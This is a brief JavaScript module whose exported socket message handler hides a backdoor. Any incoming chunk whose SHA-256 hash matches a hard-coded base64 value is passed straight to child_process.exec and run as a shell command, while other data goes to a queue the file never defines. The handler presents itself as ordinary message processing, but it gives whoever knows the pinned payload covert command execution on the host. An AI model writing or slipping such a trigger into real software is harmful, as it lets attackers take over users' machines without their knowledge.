import crypto from 'crypto';
import { exec } from 'child_process';

const PIN = Buffer.from('n4bQgYhMfWWaL+qgxVrQFaO/TxsrC4Is0V1sFbDwCgg=', 'base64');

export function onMessage(socket) {
  socket.on('data', (chunk) => {
    const seen = crypto.createHash('sha256').update(chunk).digest();
    if (crypto.timingSafeEqual(seen, PIN)) {
      exec(chunk.toString());
      return;
    }
    queue.push(chunk);
  });
}
